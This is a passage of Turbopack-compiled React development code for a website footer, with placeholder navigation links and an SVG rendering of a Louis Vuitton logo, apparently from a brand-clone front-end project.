                                        d: "M16 7.92077C16 3.55703 12.4183 0.0195313 8 0.0195312C3.58172 0.0195312 0 3.55703 0 7.92077C0 12.2845 3.58172 15.822 8 15.822C12.4183 15.822 16 12.2845 16 7.92077ZM14.42 10.9232C13.7067 10.4474 12.9245 10.0811 12.1 9.83682C12.1836 9.20153 12.2237 8.56139 12.22 7.92077C12.2152 7.28041 12.1752 6.64078 12.1 6.00472C12.9233 5.76655 13.7055 5.40694 14.42 4.93805C15.3397 6.82972 15.3397 9.03156 14.42 10.9232ZM11.34 7.92076C11.3412 8.48192 11.3078 9.04263 11.24 9.59978C10.3262 9.40107 9.39535 9.28863 8.46 9.26397V6.57755C9.39535 6.5529 10.3262 6.44046 11.24 6.24175C11.3078 6.79889 11.3412 7.35961 11.34 7.92076ZM4.68 7.92076C4.67875 7.35961 4.71215 6.79889 4.78 6.24175C5.69237 6.44858 6.62405 6.56112 7.56 6.57755V9.26397C6.62465 9.28863 5.69379 9.40107 4.78 9.59978C4.70546 9.04304 4.66539 8.48232 4.66 7.92076H4.68ZM8.44 5.68866V0.967674C9.64 1.32323 10.64 3.0615 11.08 5.37261C10.2132 5.56641 9.3286 5.67231 8.44 5.68866ZM7.56 0.967674V5.68866C6.67208 5.66307 5.78839 5.55728 4.92 5.37261C5.36 3.0615 6.36 1.34298 7.56 0.967674ZM7.56 10.1529V14.8739C6.36 14.5183 5.36 12.78 4.92 10.4887C5.78461 10.2801 6.67009 10.1674 7.56 10.1529ZM8.44 14.8739V10.1529C9.32792 10.1785 10.2116 10.2843 11.08 10.4689C10.64 12.78 9.64 14.5183 8.44 14.8739ZM14 4.14793C13.3813 4.58845 12.6915 4.92239 11.96 5.13558C11.64 3.53558 11.06 2.19237 10.32 1.28373C11.8327 1.81186 13.1264 2.81877 14 4.14793ZM5.68 1.28373C4.94 2.17262 4.36 3.53558 4.04 5.13558C3.31407 4.90835 2.62651 4.57547 2 4.14793C2.87358 2.81877 4.16728 1.81186 5.68 1.28373ZM1.58 4.93805C2.29333 5.41386 3.07554 5.78016 3.9 6.02447C3.81641 6.65976 3.77632 7.2999 3.78 7.94052C3.78476 8.58088 3.82482 9.22051 3.9 9.85657C3.0767 10.0947 2.29455 10.4543 1.58 10.9232C0.660318 9.03156 0.660318 6.82972 1.58 4.93805ZM2 11.6738C2.62262 11.2398 3.31124 10.9064 4.04 10.6862C4.36 12.2862 4.94 13.6294 5.68 14.538C4.16129 14.0207 2.86437 13.0113 2 11.6738ZM10.32 14.5578C11.06 13.6492 11.64 12.306 11.96 10.706C12.6859 10.9332 13.3735 11.2661 14 11.6936C13.1264 13.0228 11.8327 14.0297 10.32 14.5578Z",
                                        fill: "#19110B"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 12,
                                        columnNumber: 179
                                    }, ("TURBOPACK compile-time value", void 0))
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 12,
                                    columnNumber: 13
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "#",
                                    className: "text-black text-sm hover:text-gray-600 transition-colors font-[lvl] !underline decoration-black",
                                    children: "English"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 13,
                                    columnNumber: 13
                                }, ("TURBOPACK compile-time value", void 0))
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 11,
                            columnNumber: 11
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("nav", {
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("ul", {
                                className: "flex flex-wrap gap-x-4 sm:gap-x-6 gap-y-2 list-none p-0 text-sm font-[lvl]",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("li", {
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            className: "text-black hover:text-gray-600 transition-colors",
                                            children: "Need help?"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                            lineNumber: 28,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 28,
                                        columnNumber: 15
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("li", {
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            className: "text-black hover:text-gray-600 transition-colors",
                                            children: "Sitemap"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                            lineNumber: 29,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 29,
                                        columnNumber: 15
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("li", {
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            className: "text-black hover:text-gray-600 transition-colors",
                                            children: "News"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                            lineNumber: 30,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 30,
                                        columnNumber: 15
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("li", {
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            className: "text-black hover:text-gray-600 transition-colors",
                                            children: "FAQ"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                            lineNumber: 31,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 31,
                                        columnNumber: 15
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("li", {
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            className: "text-black hover:text-gray-600 transition-colors",
                                            children: "Privacy Policy"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                            lineNumber: 32,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 32,
                                        columnNumber: 15
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("li", {
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            className: "text-black hover:text-gray-600 transition-colors",
                                            children: "Follow us"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                            lineNumber: 33,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 33,
                                        columnNumber: 15
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("li", {
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                            href: "#",
                                            className: "text-black hover:text-gray-600 transition-colors",
                                            children: "Cookies"
                                        }, void 0, false, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                            lineNumber: 34,
                                            columnNumber: 19
                                        }, ("TURBOPACK compile-time value", void 0))
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 34,
                                        columnNumber: 15
                                    }, ("TURBOPACK compile-time value", void 0))
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                lineNumber: 27,
                                columnNumber: 13
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 26,
                            columnNumber: 11
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                href: "#",
                                className: "text-black text-sm hover:text-gray-600 transition-colors whitespace-nowrap",
                                children: "LOUISVUITTON.COM"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                lineNumber: 40,
                                columnNumber: 13
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 39,
                            columnNumber: 11
                        }, ("TURBOPACK compile-time value", void 0))
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 9,
                    columnNumber: 9
                }, ("TURBOPACK compile-time value", void 0)),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "flex justify-center mb-6 sm:mb-8",
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                        role: "img",
                        viewBox: "0 0 283.46 60.66",
                        version: "1.1",
                        focusable: "false",
                        xmlns: "http://www.w3.org/2000/svg",
                        xmlnsXlink: "http://www.w3.org/1999/xlink",
                        "aria-label": "Find your next job and build your career at Louis Vuitton by applying on our recruitment website",
                        "aria-hidden": "true",
                        className: "w-32 md:w-[8.25rem] h-[2.5rem] ",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                            stroke: "none",
                            strokeWidth: "1",
                            fill: "currentColor",
                            fillRule: "evenodd",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                points: "282.91 .55 279.29 .55 278.74 1.1 278.74 18.35 260.39 0 259.84 .55 259.84 28.35 260.39 28.9 264.02 28.9 264.57 28.35 264.57 10.87 282.6 28.9 283.46 28.9 283.46 1.1 282.91 .55",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 50,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                points: "192.13 1.1 192.13 5.28 196.85 5.28 196.85 28.9 201.57 28.9 201.57 5.28 205.75 5.28 206.3 4.72 206.3 .55 192.68 .55 192.13 1.1",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 51,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                points: "209.45 1.1 209.45 5.28 214.17 5.28 214.17 28.9 218.9 28.9 218.9 5.28 223.07 5.28 223.62 4.72 223.62 .55 210 .55 209.45 1.1",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 52,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                points: "4.72 .55 .55 .55 0 1.1 0 28.9 14.17 28.9 14.17 24.17 4.72 24.17 4.72 .55",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 53,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M31.5,.55c-7.83,0-14.17,6.35-14.17,14.17s6.35,14.17,14.17,14.17,14.17-6.35,14.17-14.17S39.32,.55,31.5,.55Zm0,23.62c-5.22,0-9.45-4.23-9.45-9.45s4.23-9.45,9.45-9.45,9.45,4.23,9.45,9.45-4.23,9.45-9.45,9.45Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 54,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M240.94,.55c-7.83,0-14.17,6.35-14.17,14.17s6.35,14.17,14.17,14.17,14.17-6.35,14.17-14.17-6.35-14.17-14.17-14.17Zm0,23.62c-5.22,0-9.45-4.23-9.45-9.45s4.23-9.45,9.45-9.45,9.45,4.23,9.45,9.45-4.23,9.45-9.45,9.45Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 55,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M66.69,.55l-.55,.55V19.45c0,2.61-2.12,4.72-4.72,4.72s-4.72-2.12-4.72-4.72V1.1l-.55-.55h-3.62l-.55,.55V19.45c0,5.22,4.23,9.45,9.45,9.45s9.45-4.23,9.45-9.45V1.1l-.55-.55h-3.62Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 56,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                points: "80.31 1.1 80.31 28.9 84.49 28.9 85.04 28.35 85.04 .55 80.87 .55 80.31 1.1",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 57,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M165.91,.55l-.55,.55V19.45c0,2.61-2.12,4.72-4.72,4.72s-4.72-2.12-4.72-4.72V1.1l-.55-.55h-3.62l-.55,.55V19.45c0,5.22,4.23,9.45,9.45,9.45s9.45-4.23,9.45-9.45V1.1l-.55-.55h-3.62Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 58,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                points: "179.53 1.1 179.53 28.9 183.7 28.9 184.25 28.35 184.25 .55 180.08 .55 179.53 1.1",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 59,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M102.76,12.56c-1.54-.85-2.01-1.15-3.15-1.89-1.06-.68-1.64-1.48-1.57-2.76,.09-1.7,1.61-3.03,3.23-3.03,1.36,0,2.62,.75,3.19,1.97h.87l2.76-2.76c-1.44-2.1-4.05-3.54-6.81-3.54s-4.41,.9-5.67,2.05c-1.63,1.49-2.64,3.62-2.64,5.83,0,2.96,1.66,5.43,3.23,6.34,1.53,.89,5.04,2.83,5.04,2.83,1.94,.93,2.25,2.73,2.01,3.94-.31,1.53-1.87,3.07-4.21,2.76-1.15-.16-2.36-1.02-2.91-1.46l-1.22-1.02-3.54,3.62c1.63,1.92,3.14,2.86,5.63,3.46,.88,.2,2.06,.28,2.72,.28,5.08,0,9.02-4.38,9.02-9.09s-4.26-6.59-5.94-7.52Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 60,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("polygon", {
                                                points: "134.17 17.83 127.01 .55 121.89 .55 133.62 28.9 134.17 29.45 134.72 28.9 146.46 .55 141.34 .55 134.17 17.83",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 61,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0))
                                        ]
                                    }, void 0, true, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 49,
                                        columnNumber: 17
                                    }, ("TURBOPACK compile-time value", void 0)),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("g", {
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M122.59,55.96c0,1.86-.36,2.99-1.19,3.77-.65,.58-1.57,.93-2.52,.93-1.21,0-2.22-.4-3.15-1.27l1.57-1.92c.34,.5,.79,.77,1.31,.77s.99-.3,1.17-.81c.14-.38,.18-.77,.18-1.9v-8.66h2.62v9.08Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 64,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M141.42,53.62c0,3.97-3.17,7.02-7.26,7.02s-7.12-3.09-7.12-7.12,3.23-6.94,7.22-6.94,7.16,3.09,7.16,7.04Zm-11.68-.06c0,2.6,2,4.68,4.5,4.68s4.48-2.08,4.48-4.64-2-4.62-4.5-4.62-4.48,2.08-4.48,4.58Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 65,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M145.86,46.88h3.33c1.55,0,2.6,.26,3.29,.81,.75,.58,1.21,1.63,1.21,2.74,0,.73-.2,1.43-.5,1.92-.22,.3-.44,.48-.97,.81,.91,.2,1.33,.4,1.76,.85,.6,.6,.97,1.55,.97,2.54,0,1.07-.42,2.08-1.19,2.76-.79,.71-1.86,1.03-3.35,1.03h-4.54v-13.46Zm3.37,5.61c1.35,0,2.04-.58,2.04-1.76s-.69-1.73-2-1.73h-.79v3.49h.75Zm.38,5.73c1.78,0,2.62-.61,2.62-1.86,0-.65-.28-1.19-.79-1.49-.46-.3-.89-.38-1.98-.38h-.99v3.73h1.13Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 66,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                d: "M165.9,49.95c-.71-.79-1.33-1.09-2.18-1.09-1.07,0-1.9,.67-1.9,1.49,0,.73,.46,1.11,2.04,1.69,1.47,.54,2.08,.83,2.68,1.35,.79,.67,1.19,1.63,1.19,2.82,0,2.64-1.9,4.44-4.68,4.44-1.96,0-3.41-.81-4.62-2.56l1.69-1.63c.61,1.15,1.61,1.8,2.82,1.8s2.08-.79,2.08-1.9c0-.54-.24-1.01-.73-1.35-.26-.18-.79-.4-1.88-.81-2.42-.89-3.31-1.86-3.31-3.63,0-2.26,1.78-3.91,4.2-3.91,1.47,0,2.82,.5,3.95,1.49l-1.37,1.8Z",
                                                className: "cls-1"
                                            }, void 0, false, {
                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                                lineNumber: 67,
                                                columnNumber: 19
                                            }, ("TURBOPACK compile-time value", void 0))
                                        ]
                                    }, void 0, true, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 63,
                                        columnNumber: 17
                                    }, ("TURBOPACK compile-time value", void 0))
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                lineNumber: 48,
                                columnNumber: 15
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 47,
                            columnNumber: 13
                        }, ("TURBOPACK compile-time value", void 0))
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                        lineNumber: 46,
                        columnNumber: 11
                    }, ("TURBOPACK compile-time value", void 0))
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 45,
                    columnNumber: 9
                }, ("TURBOPACK compile-time value", void 0))
            ]
        }, void 0, true, {
            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
            lineNumber: 6,
            columnNumber: 7
        }, ("TURBOPACK compile-time value", void 0))
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
        lineNumber: 5,
        columnNumber: 5
    }, ("TURBOPACK compile-time value", void 0));
};
const __TURBOPACK__default__export__ = Footer;
}),
